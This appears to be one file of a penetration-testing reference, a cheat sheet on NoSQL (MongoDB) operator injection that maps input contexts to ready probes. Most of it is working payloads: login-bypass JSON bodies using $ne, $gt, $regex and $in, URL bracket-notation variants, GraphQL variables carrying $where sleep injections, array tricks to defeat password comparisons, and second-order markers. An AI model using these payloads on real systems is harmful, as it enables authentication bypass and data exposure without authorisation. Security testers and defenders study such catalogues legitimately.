# Injection Points & Contexts

Where your input lands — and whether the stack **coerces it into an object/array** —
decides whether operator injection is even possible. This file enumerates every entry
point and the exact probe for each. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## The coercion question (ask it first)

Operator injection needs your value to arrive at the driver as a **nested object or
array**, not a string. Frameworks that do this for you:

- **Express / Node** with `body-parser`/`qs`: `user[$ne]=x` in a form body or query string
  becomes `{user:{$ne:"x"}}`. A raw JSON body `{"user":{"$ne":null}}` arrives as an object.
- **PHP** (`MongoDB` driver / legacy): `user[$ne]=x` → `$_GET['user']=['$ne'=>'x']`.
- **Any API** that `JSON.parse`s the body and splats it into `collection.find(body)`.

If the stack **casts to string** (`String(input)`, a typed schema, Mongoose `SchemaType`
`String` with `{ typeCast }`), operator injection is blocked — fall back to **syntax
injection** (`$where`, engine-native).

---

## §A — JSON body operator injection ★

The cleanest vector. Replace a string value with an operator object.
```json
POST /login  {"username":{"$ne":null},"password":{"$ne":null}}
POST /api/products  {"filter":{"price":{"$gt":0}}}          // widen a listing
POST /search  {"q":{"$regex":".*"}}                          // match everything
```
⚑ Nest operators inside the field the app expects: if it does `find({user:body.username})`,
send `{"username":{"$ne":null}}`. If it splats the whole body (`find(body)`), you can also
add **top-level** operators like `$where`:
```json
{"username":"wiener","password":"peter","$where":"1"}        // test JS evaluation
```

---

## §B — Query-string / form operator injection (bracket notation) ★

When the endpoint is `GET` or form-urlencoded, use PHP/Express **array bracket syntax** so
the parser builds the nested object for you.
```
username[$ne]=invalid&password[$ne]=invalid
login[$regex]=^adm&pass[$ne]=x
price[$gt]=0
user[$exists]=true
login[$nin][]=admin&login[$nin][]=guest&pass[$ne]=x         // array operand ($nin/$in)
```
⚑ URL-encode the brackets if the WAF/path parser is fussy: `username%5B%24ne%5D=invalid`.
`$` is `%24`, `[` is `%5B`, `]` is `%5D`. Some stacks need `[$ne]` *not* encoded to trigger
the array parse — try both.

---

## §C — Login / authentication forms

The marquee target: a `find({user,pass})` that returns a session on any match.
- **String context** (value cast to string) → syntax injection into `$where` if present,
  or `admin'-- ` style for CQL/Cypher back-ends.
- **Object context** (operator injection) → `{"$ne":null}` / `{"$gt":""}` / `{"$regex":".*"}`.
```json
{"username":{"$ne":null},"password":{"$ne":null}}            // first user in the collection
{"username":"admin","password":{"$ne":"wrong"}}             // force admin if you know the user
{"username":{"$in":["admin","administrator","root"]},"password":{"$gt":""}}
```
⚑ `{"$ne":null}` logs you in as **whichever document the driver returns first** — often not
admin. Pin the user (`"username":"admin"`) and only operator-ize the password, or use
`$regex`/`$in` to steer (`05`).

---

## §D — Search / filter / sort / listing params

Any field reaching a `find`/`aggregate` filter: `q`, `search`, `filter`, `category`,
`sort`, `order`, `limit`, `where`, `id`.
```
category[$ne]=none          // return every category
q[$regex]=.*                // match-all search
sort[$where]=...            // sort/aggregate args that reach a pipeline stage
```
⚑ A `sort`/`orderBy` that reaches an aggregation pipeline or a GraphQL resolver can smuggle
a `$where`/script (see Elasticsearch Painless-via-`sort` writeups, `04` §H).

---

## §E — REST & GraphQL passthrough (→ `../graphql`)

APIs that forward structured input into a Mongo query are operator-injection factories.
- **REST:** a JSON `filter`/`query` field passed to `collection.find()` verbatim.
- **GraphQL:** a `JSON`/custom-scalar/`FilterInput` argument carried in **`variables`** maps
  straight onto driver operators — the GraphQL-native NoSQLi.
```json
{"query":"query($f:JSON){users(filter:$f){email}}","variables":{"f":{"password":{"$ne":null}}}}
{"query":"query($f:JSON){login(filter:$f){token}}","variables":{"f":{"user":"admin","pass":{"$gt":""}}}}
{"query":"query($f:JSON){notes(filter:$f){body}}","variables":{"f":{"$where":"sleep(3000)||true"}}}
```
⚑ Deliver operator objects in `variables` (typed `JSON`/`Any`), not inline in the query
string — see `../graphql` §2 for the full passthrough matrix and WAF-evasion rationale.

---

## §F — Headers, cookies & stored fields (second-order)

- **Headers/cookies** echoed into a lookup (`X-User`, session blobs, JSON cookies) — if the
  value is JSON-parsed into a query, operator injection applies.
- **Second-order:** a stored value (profile name, note, API object) later read into a
  `$where` string or a `find()` filter detonates then. Plant `admin'-- ` / `{"$gt":""}`-style
  markers on write, exercise every downstream read (`05`, `../sqli` §I1 for the pattern).

---

## §G — Array / type coercion from urlencoded ★

Beyond bracket-operators, the array/type coercion of `qs`/PHP is itself a bug primitive:
```
param=x            → "x"                 (string)
param[]=x          → ["x"]               (array  — breaks code expecting a string, or
                                          satisfies $in/$nin style comparisons)
param[$ne]=x       → {"$ne":"x"}         (operator object)
param[a]=x         → {"a":"x"}           (arbitrary nested object)
```
⚑ **Array-where-scalar**: sending `param[]=x` turns a string into an array. A `String(input)`
cast then yields `"x"` (one element) or `"x,y"` (joined) — but a raw comparison `field ==
input` against an array, or a regex built from an array, can throw or match unexpectedly.
Also: `password[]=a&password[]=b` can defeat a naive `password === stored` check by making
the operand an array object. Try `[]`, `[$ne]`, and `[a]` forms on every parameter.

---

## Context → technique quick map

| Input lands in… | First probe | Catalog |
|---|---|---|
| JSON body value | `{"$ne":null}` / `{"$gt":""}` | `03` §B |
| Query-string / form value | `param[$ne]=x` | `03` §B |
| Login user+pass | `{"$ne":null}` both, or pin user + `$regex` pass | `03` §B/§D, `05` |
| Search/sort/filter | `param[$ne]=none`, `q[$regex]=.*` | `03` §B |
| GraphQL/REST `filter` var | operator object in `variables` | `03` §B, `../graphql` |
| String-cast value (no coercion) | `$where` syntax / engine-native `'`,`;`,`{}` | `03` §C/§H |
| Stored then re-read | plant marker, exercise downstream | `03` §C, `05` |

> Probe coercion on **every** parameter with `param[$ne]=x` and a JSON `{"$ne":null}` before
> anything else — it's one request and it decides your entire approach.
